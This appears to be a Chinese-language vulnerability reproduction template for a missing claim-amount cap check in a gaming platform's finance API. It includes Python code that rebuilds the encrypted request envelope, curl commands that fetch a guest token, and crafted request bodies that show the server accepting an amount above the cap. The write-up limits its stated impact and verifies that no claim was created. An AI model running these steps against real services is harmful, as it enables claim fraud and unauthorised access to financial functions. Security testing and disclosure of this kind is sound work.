# 理赔 applyClaim 金额上限校验缺失（可复现模板）

目标形态：大厅 H5（/hall/api/finance/claim/*），请求体为前端 AES-128-CBC 密文信封。
以下 TARGET/SITE/TOKEN 为占位；token、站点 id、key/iv 一律从当次站点现场取，不要复用历史值。

## 0. 信封（从前端 bundle 还原，实测参数形态）
```
key = md5(token + md5hex(token))[2:18]      # 16 字符 ASCII，用于 AES-128
iv  = "5421698523412578"                     # 固定 16 字符
body = base64(AES-128-CBC-PKCS7(JSON))
headers: token: <token>; sitecode: <SITE>; x-data-mode: chipher; Content-Type: application/json
```
python 片段：
```python
import base64, hashlib, json
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

def enc(token, obj, iv=b"5421698523412578"):
    t = hashlib.md5(token.encode()).hexdigest()
    key = hashlib.md5((token + t).encode()).hexdigest()[2:18].encode()
    ct = AES.new(key, AES.MODE_CBC, iv).encrypt(pad(json.dumps(obj, separators=(",", ":")).encode(), 16))
    return base64.b64encode(ct).decode()

def dec(token, b64, iv=b"5421698523412578"):
    t = hashlib.md5(token.encode()).hexdigest()
    key = hashlib.md5((token + t).encode()).hexdigest()[2:18].encode()
    return AES.new(key, AES.MODE_CBC, iv).decrypt(base64.b64decode(b64)).decode()
```

## 1. 取边缘 cookie 与游客 token
```bash
curl -sS -D- -o /dev/null 'https://<TARGET>/hall/ipCheck' -H 'sitecode: <SITE>' -H 'domain: <TARGET_HOST>'
# 200，Set-Cookie: acw_tc=...
curl -sS 'https://<TARGET>/hall/api/gohal/getSysInfo?siteCode=<SITE>'
# 200，data 内含游客 token（自动下发，无需注册）
```

## 2. 读自身理赔档案与上限
```
POST /hall/api/finance/claim/userInfo          body {}
POST /hall/api/finance/claim/abnormalRecordType body {"claimType":3}
```
回显形态：
```json
{"code":1,"data":{"applyMinAmount":"15","claimAmount":"0","last30DaysDeposit":"0","totalDeposit":"0"}}
{"code":1,"data":{"abnormalRecordTypeList":[1],"claimAmountMax":"0"}}
```
`claimAmountMax="0"` = 该账户无异常扣款记录/无可用理赔额度。

## 3. 核心：金额门对照
同一请求体，只改 claimAmount：
```json
{"claimType":3,"startTime":<now-20d 秒>,"endTime":<now 秒>,"claimAmount":"<X>",
 "abnormalRecordType":1,"notifyEmail":"","reason":"","submit":true,"fileList":[]}
```
- X = "0"  → `{"errorCode":41050,"code":0,"msg":"Claim amount is incorrect"}`（低于 applyMinAmount，阴性对照）
- X = "15" → `{"errorCode":41050,"code":0,"msg":"Please enter the reason for application"}`（> claimAmountMax=0 却通过金额门）

判据：错误消息由金额校验变成下一字段校验 = 上限未被服务端校验。

## 4. 继续补表单（说明影响边界）
按前端原文依次补 reason、证据文件（POST /hall/api/backstage/upload，Upload-Business-Id: claim，Image-Validation-Mode: loose，multipart uploadfile=...）→ 再补 fileList=[{"type":1,"url":"<OSS URL>"}]。
后续被「必须选择真实异常扣款记录」拦住（claimType=3，游客无记录、claimAmountMax=0 无法合法补全），受理止步。

## 5. 对账（必须做，否则不算见血）
```
POST /hall/api/finance/claim/claimRecord      body {}   → {"list":[],"total":0}
POST /hall/api/finance/user/accountTotalV2    body {}   → {"balance":"2000"}
```
索赔单未生成、余额逐字不变 → 该缺陷仅是「金额上限校验缺失」，不得写成已入账/已出款。

## 常见失败原因
- 明文 body 直接发 → 网关解密失败/参数错误；必须走 chipher 信封且 header 齐全。
- token 与 sitecode 不同租户 → 一律 code!=1 或 401 类。
- 复用了别站的 key/iv/token → 解密乱码。
- 把「推进到 next field」当成提交成功；判定必须有 claimRecord/余额回读对照。